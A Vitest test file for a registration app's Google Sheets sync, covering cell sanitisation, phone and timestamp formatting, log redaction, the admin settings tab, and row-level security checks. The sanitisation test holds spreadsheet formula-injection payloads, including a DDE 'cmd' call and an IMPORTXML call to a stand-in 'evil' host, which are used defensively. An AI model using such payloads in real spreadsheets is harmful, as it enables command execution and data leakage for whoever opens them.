import fs from 'node:fs';
import path from 'node:path';
import { describe, expect, it, vi } from 'vitest';
import { render, screen, fireEvent, waitFor } from '@testing-library/react';
import i18n from '../i18n';
import {
  computeExponentialBackoffSeconds,
  extractSpreadsheetId,
  formatPhoneAsSheetText,
  formatTimestampIst,
  sanitizeSheetCell,
  sanitizeSyncErrorMessage,
} from '../lib/sheetSyncUtils';
import { AdminGoogleSheetsTab } from '../components/admin/AdminGoogleSheetsTab';
import { buildFallbackBundle } from '../services/publicEventService';
import type { SheetSyncSummary } from '../types/database';
import * as adminService from '../services/adminService';

describe('Google Sheets Security, Formatting, and Outbox Synchronization', () => {
  it('neutralizes CSV and spreadsheet formula injection payloads cleanly', () => {
    expect(sanitizeSheetCell('=SUM(A1:A5)')).toBe("'=SUM(A1:A5)");
    expect(sanitizeSheetCell('+cmd|"/c calc"!A0')).toBe("'+cmd|\"/c calc\"!A0");
    expect(sanitizeSheetCell('-2+3+cmd')).toBe("'-2+3+cmd");
    expect(sanitizeSheetCell('@SUM(1,1)')).toBe("'@SUM(1,1)");
    expect(sanitizeSheetCell('\t=IMPORTXML("http://evil")')).toBe("'=IMPORTXML(\"http://evil\")");
    expect(sanitizeSheetCell('Soham Rajesh Magar')).toBe('Soham Rajesh Magar');
    expect(sanitizeSheetCell(null)).toBe('');
  });

  it('preserves phone numbers as text without losing formatting', () => {
    expect(formatPhoneAsSheetText('9876543210')).toBe('9876543210');
    expect(formatPhoneAsSheetText('+918433716465')).toBe("'+918433716465");
    expect(formatPhoneAsSheetText('')).toBe('');
  });

  it('formats timestamps cleanly in Asia/Kolkata IST and computes capped exponential backoff', () => {
    const formatted = formatTimestampIst('2027-11-13T12:30:00.000Z');
    expect(formatted).toMatch(/13\/11\/2027/);
    expect(formatted.toLowerCase()).toContain('pm');

    expect(computeExponentialBackoffSeconds(1)).toBe(30);
    expect(computeExponentialBackoffSeconds(2)).toBe(60);
    expect(computeExponentialBackoffSeconds(3)).toBe(120);
    expect(computeExponentialBackoffSeconds(10)).toBe(3600);
  });

  it('scrubs phone numbers and email addresses from sync error logs', () => {
    const scrubbed = sanitizeSyncErrorMessage(
      'Failed syncing mobile 9876543210 or email bhakt@example.org due to 429 quota'
    );
    expect(scrubbed).not.toContain('9876543210');
    expect(scrubbed).not.toContain('bhakt@example.org');
    expect(scrubbed).toContain('[PHONE_REDACTED]');
    expect(scrubbed).toContain('[EMAIL_REDACTED]');
  });

  it('extracts spreadsheet ID cleanly from full Google Sheets URLs or raw IDs', () => {
    expect(
      extractSpreadsheetId(
        'https://docs.google.com/spreadsheets/d/1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms/edit#gid=0'
      )
    ).toBe('1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms');
    expect(extractSpreadsheetId('1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms')).toBe(
      '1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms'
    );
  });

  it('renders Settings -> Google Sheets Integration with real database status and zero exposed secrets', async () => {
    await i18n.changeLanguage('en');
    const bundle = buildFallbackBundle();

    const invokeSpy = vi
      .spyOn(adminService, 'invokeGoogleSheetsSync')
      .mockResolvedValue({
        data: { ok: true, spreadsheetTitle: 'Shri Siddhivinayak Padayatra 2027 — Registrations' },
        errorCode: null,
        status: 200,
      });

    const summary: SheetSyncSummary = {
      connected: true,
      gsheetEnabled: true,
      spreadsheetId: '1TestSheetId12345',
      worksheetName: 'Registrations',
      summaryWorksheet: 'Event Summary',
      lastSyncAt: '2027-11-13T12:00:00.000Z',
      syncedCount: 42,
      pendingCount: 1,
      failedCount: 2,
      recentJobs: [
        {
          id: 'job-1',
          event_id: bundle.event.id,
          participant_id: 'p-1',
          registration_code: 'SSNP27-A1B2C3',
          operation_type: 'upsert_registration',
          sync_status: 'failed',
          attempt_count: 2,
          last_error: 'HTTP_429_RATE_LIMIT',
          next_retry_at: '2027-11-13T12:02:00.000Z',
          created_at: '2027-11-13T12:00:00.000Z',
          completed_at: null,
        },
      ],
    };

    const { container } = render(
      <AdminGoogleSheetsTab
        eventId={bundle.event.id}
        settings={{
          ...bundle.settings,
          gsheet_enabled: true,
          gsheet_spreadsheet_id: '1TestSheetId12345',
          gsheet_last_sync_at: '2027-11-13T12:00:00.000Z',
        }}
        summary={summary}
        accessToken="admin-jwt-placeholder"
        onRefresh={async () => {}}
      />
    );

    expect(screen.getByText(/Settings → Google Sheets Integration/i)).toBeInTheDocument();
    expect(screen.getByText(/^Connected$/i)).toBeInTheDocument();
    expect(screen.getByText('42')).toBeInTheDocument();
    expect(screen.getByText('SSNP27-A1B2C3')).toBeInTheDocument();
    expect(screen.getByText('HTTP_429_RATE_LIMIT')).toBeInTheDocument();

    const openLink = screen.getByRole('link', { name: /Open Connected Spreadsheet/i });
    expect(openLink).toHaveAttribute(
      'href',
      'https://docs.google.com/spreadsheets/d/1TestSheetId12345/edit'
    );

    expect(container.textContent).not.toContain('BEGIN PRIVATE KEY');
    expect(container.textContent).not.toContain('GOOGLE_SERVICE_ACCOUNT_PRIVATE_KEY');

    fireEvent.click(screen.getByRole('button', { name: /Test Connection/i }));
    await waitFor(() => {
      expect(invokeSpy).toHaveBeenCalledWith(
        expect.objectContaining({
          action: 'test_connection',
          eventId: bundle.event.id,
          spreadsheetId: '1TestSheetId12345',
        }),
        'admin-jwt-placeholder'
      );
    });

    invokeSpy.mockRestore();
  });

  it('enforces atomic locking, non-secret column projection, and admin-only RLS on outbox sync infrastructure', () => {
    const migration008 = fs.readFileSync(
      path.resolve(process.cwd(), 'supabase/migrations/008_route_references_and_google_sheets_sync.sql'),
      'utf8'
    );
    const migration011 = fs.readFileSync(
      path.resolve(process.cwd(), 'supabase/migrations/011_atomic_claim_sheet_sync_jobs.sql'),
      'utf8'
    );
    const syncWorker = fs.readFileSync(
      path.resolve(process.cwd(), 'supabase/functions/google-sheets-sync/index.ts'),
      'utf8'
    );

    expect(migration008).toContain('ENABLE ROW LEVEL SECURITY');
    expect(migration008).toContain('sheet_sync_jobs_admin_all');
    expect(migration008).toContain('trg_participants_enqueue_sheet_sync');
    expect(migration008).toContain('trg_attendance_enqueue_sheet_sync');
    expect(migration008).toContain('trg_distributions_enqueue_sheet_sync');
    expect(migration008).toContain('anonymize_delete');

    expect(migration011).toContain('FOR UPDATE SKIP LOCKED');
    expect(migration011).toContain('REVOKE ALL ON FUNCTION public.claim_sheet_sync_jobs');

    expect(syncWorker).toContain("claim_sheet_sync_jobs");
    expect(syncWorker).not.toContain('recovery_pin_hash');
    expect(syncWorker).not.toContain('recovery_pin_salt');
    expect(syncWorker).not.toContain('token_hash');
    expect(syncWorker).not.toContain(".from('participants')\n                    .select('*')");
  });
});
